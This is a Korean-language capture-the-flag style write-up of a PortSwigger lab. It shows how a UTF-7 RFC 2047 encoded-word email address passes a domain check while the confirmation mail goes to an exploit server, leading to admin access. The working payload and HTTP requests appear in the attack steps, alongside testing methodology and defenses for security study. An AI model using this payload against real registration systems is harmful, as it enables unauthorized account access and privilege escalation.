# Lab: Bypassing access controls using email address parsing discrepancies

## 개요

- **난이도**: Expert
- **주제**: Business Logic — 이메일 파서 불일치 / RFC 2047 encoded-word / UTF-7 / 도메인 검증 우회
- **링크**: https://portswigger.net/web-security/logic-flaws/examples/lab-logic-flaws-bypassing-access-controls-using-email-address-parsing-discrepancies

## 목표

이메일 주소 파싱 불일치를 이용해 **허용되지 않은 도메인으로 계정을 등록**하고,
관리자 권한을 얻어 `carlos` 를 삭제한다.

- 허용 도메인: `@ginandjuice.shop`
- 목표: exploit server 이메일로 가입 확인 → 관리자 패널 접근 → `carlos` 삭제

## 배경 개념 — 이메일 파서 불일치

```
[검증과 실제 사용의 분리]
  서버는 이메일 주소를 여러 단계에서 서로 다른 라이브러리/파서로 처리한다.
    1) 회원가입 검증: 도메인이 @ginandjuice.shop 인지 확인
    2) 메일 발송    : 이메일 주소를 파싱해 실제 수신자 결정

  두 파서가 같은 문자열을 다르게 해석하면,
  "검증은 통과하지만 메일은 공격자에게 가는" 주소를 만들 수 있다.

[RFC 2047 encoded-word]
  이메일 헤더에는 다음과 같은 encoded-word 표기가 허용된다.
    =?charset?encoding?encoded-text?=
  예) =?utf-7?q?...?=@ginandjuice.shop

  일부 파서는 encoded-word 를 디코딩해 주소로 해석하고,
  다른 파서는 문자열 그대로/도메인 suffix 만 보고 판단한다.
```

```
[UTF-7의 활용]
  UTF-7 에서 @ 는 &AEA-, 공백은 &ACA- 로 표현된다.

  검증 파서: 문자열 끝의 @ginandjuice.shop 을 보고 허용
  메일 파서: encoded-word 를 디코딩해 attacker@<exploit-domain> 을 수신자로 해석
  → 확인 메일이 exploit server 로 배달된다.
```

## 취약 지점

```
[근본 원인]
  1) 이메일 검증 로직과 메일 발송/파싱 로직이 서로 다른 파서를 사용한다.
  2) encoded-word(RFC 2047) 표기를 주소 검증 단계에서 정규화/거부하지 않는다.
  3) 도메인 검증을 단순 suffix(@ginandjuice.shop)로 수행한다.
  4) UTF-7 등 덜 일반적인 인코딩을 위협으로 탐지하지 않는다.
  5) 검증한 주소와 실제 메일 수신 주소의 일치성을 보장하지 않는다.
```

## 공격 단계

### 1단계 — 등록 제한 확인

`/register` 에서 허용되지 않은 도메인으로 가입을 시도한다.

```
email: foo@exploit-server.net
```

```
[결과]
  "이메일 도메인은 ginandjuice.shop 이어야 한다"는 오류
  → 서버가 도메인 검증을 수행한다.
```

### 2단계 — 인코딩별 검증 차이 확인

다양한 encoded-word 표기로 검증 우회 가능성을 확인한다.

```
=?iso-8859-1?q?=61=62=63?=foo@ginandjuice.shop   → 차단
=?utf-8?q?=61=62=63?=foo@ginandjuice.shop        → 차단
=?utf-7?q?&AGEAYgBj-?=foo@ginandjuice.shop       → 통과(별도 오류 없음)
```

```
[추론]
  서버는 iso-8859-1/utf-8 encoded-word 는 보안 위협으로 탐지하지만,
  UTF-7 encoded-word 는 탐지하지 못한다.
```

### 3단계 — UTF-7 encoded-word 로 확인 메일 수신자 조작

exploit server 의 이메일 ID를 확인하고 다음 형식으로 가입한다.

```
=?utf-7?q?attacker&AEA-exploit-<ID>.exploit-server.net&ACA-?=@ginandjuice.shop
```

```
[디코딩]
  &AEA-  → @
  &ACA-  → 공백
  encoded-word 내부: attacker@exploit-<ID>.exploit-server.net

[파서별 해석]
  검증 파서: ...?=@ginandjuice.shop → 허용 도메인으로 판단
  메일 파서: attacker@exploit-<ID>.exploit-server.net 로 발송
```

```http
POST /register HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=<username>&email=<UTF-7 payload>&password=<password>
```

```
[결과]
  "Please check your emails for your account registration link"
```

### 4단계 — 확인 메일 클릭 및 로그인

exploit server 의 Email client 에서 확인 메일이 도착한 것을 확인한다.
수신자가 `attacker@exploit-<ID>.exploit-server.net` 로 해석되어 배달된 것이다.

```
GET /register?temp-registration-token=<token> HTTP/1.1
Host: <lab-host>
```

```
→ "Account registration successful!"
```

등록한 계정으로 로그인한다.

```http
POST /login HTTP/1.1
Host: <lab-host>
Content-Type: application/x-www-form-urlencoded

csrf=<token>&username=<username>&password=<password>
```

```
[결과]
  302 → /my-account?id=<username>
  → 해당 계정이 관리자 권한을 가진 것으로 처리됨
```

### 5단계 — 관리자 패널에서 carlos 삭제

```http
GET /admin HTTP/1.1
Host: <lab-host>
Cookie: session=<session>
```

```http
GET /admin/delete?username=carlos HTTP/1.1
Host: <lab-host>
Cookie: session=<session>
```

```
[정리]
  허용 도메인 검증 확인
    → UTF-7 encoded-word 가 검증을 통과하는 것 확인
    → encoded-word 안에 exploit server 주소를 넣어 가입
    → 확인 메일이 exploit server 로 배달됨
    → 계정 활성화/로그인 → 관리자 패널 → carlos 삭제 → 랩 해결
```

## 이메일 파서 불일치 테스트 방법론

```
[1] 도메인/주소 검증 지점 찾기
  - 회원가입, 이메일 변경, 비밀번호 재설정, 초대 등.
  - 허용 도메인/차단 도메인 규칙 확인.

[2] 검증 파서와 사용 파서 비교
  - 검증: suffix 검사, 정규식, 라이브러리 파서 중 무엇인지.
  - 사용: 메일 발송 라이브러리가 같은 문자열을 어떻게 해석하는지.
  - 두 결과가 달라지는 입력을 찾는다.

[3] 인코딩/표기 변형 시도
  - RFC 2047 encoded-word (Q/B encoding).
  - iso-8859-1, utf-8, utf-7 등 charset 차이.
  - 주석, 따옴표, 괄호, 공백, 유니코드 정규화, 특수 문자.
  - 대소문자/IDN/punycode 변형.

[4] 실제 수신자 검증
  - 확인 메일이 어느 주소로 도착하는지 직접 확인.
  - 검증 통과 주소와 실제 수신 주소가 같은지 비교.

[5] 권한 영향 확인
  - 가입/인증 후 얻는 권한(관리자 여부) 확인.
```

## 방어

```
[근본 원칙]
  이메일 주소는 하나의 신뢰된 파서로 정규화하고,
  검증·저장·메일 발송에 동일한 정규화 결과를 사용한다.
  encoded-word 같은 헤더 표기는 주소 입력에서 허용하지 않는다.

[구체적 방어]
  1. 단일 파서/정규화 파이프라인
     - 검증, 저장, 메일 발송 모두 같은 라이브러리와 정규화 결과 사용.
     - 검증한 주소와 실제 발송 주소가 동일함을 보장.

  2. encoded-word 거부
     - 이메일 주소 필드에서 `=?charset?...?=` 패턴을 명시적으로 거부.
     - RFC 2047 은 헤더 표시용이며 addr-spec 입력에 허용하지 않는다.

  3. 엄격한 도메인 검증
     - suffix 비교가 아니라 파싱된 도메인을 정확히 비교.
     - IDN/punycode/유니코드 정규화 후 비교.
     - 허용 도메인은 화이트리스트로 관리.

  4. 안전한 기본 권한
     - 도메인 기반 권한 부여를 지양하고 서버 측 role 테이블 사용.
     - 가입 직후 권한은 최소 권한으로 설정.

  5. 테스트
     - 인코딩 변형, parser differential, 수신자 불일치 테스트를 자동화.
     - 가입 확인 메일의 실제 수신자와 검증된 주소를 비교하는 회귀 테스트.
```

## 핵심 정리

- 서버는 이메일 도메인을 검증했지만, **검증 파서와 메일 발송 파서가 달라** UTF-7 encoded-word 로 우회할 수 있었다.
- `=?utf-7?q?attacker&AEA-<exploit-domain>&ACA-?=@ginandjuice.shop` 는 검증에서는 `@ginandjuice.shop` 으로 보이지만, 메일 파서는 `attacker@<exploit-domain>` 로 해석해 확인 메일을 공격자에게 보냈다.
- 확인 메일을 통해 계정을 활성화하자 관리자 권한이 부여되어 `carlos` 를 삭제할 수 있었다.
- 방어는 **단일 파서/정규화 + encoded-word 거부 + 엄격한 도메인 비교 + 서버 측 역할 관리**이다.

## 배운 점

- 이메일 주소는 단순 문자열이 아니라 여러 파서가 존재하는 복잡한 문법이다.
- "검증 통과"와 "실제 수신자"가 다를 수 있다는 점이 파서 불일치 취약점의 핵심이다.
- 덜 일반적인 인코딩(UTF-7 등)과 RFC 2047 encoded-word 는 필터를 우회하는 좋은 표적이 된다.
- 도메인 기반 권한 부여는 파서 불일치와 결합하면 관리자 권한 상승으로 이어질 수 있다.
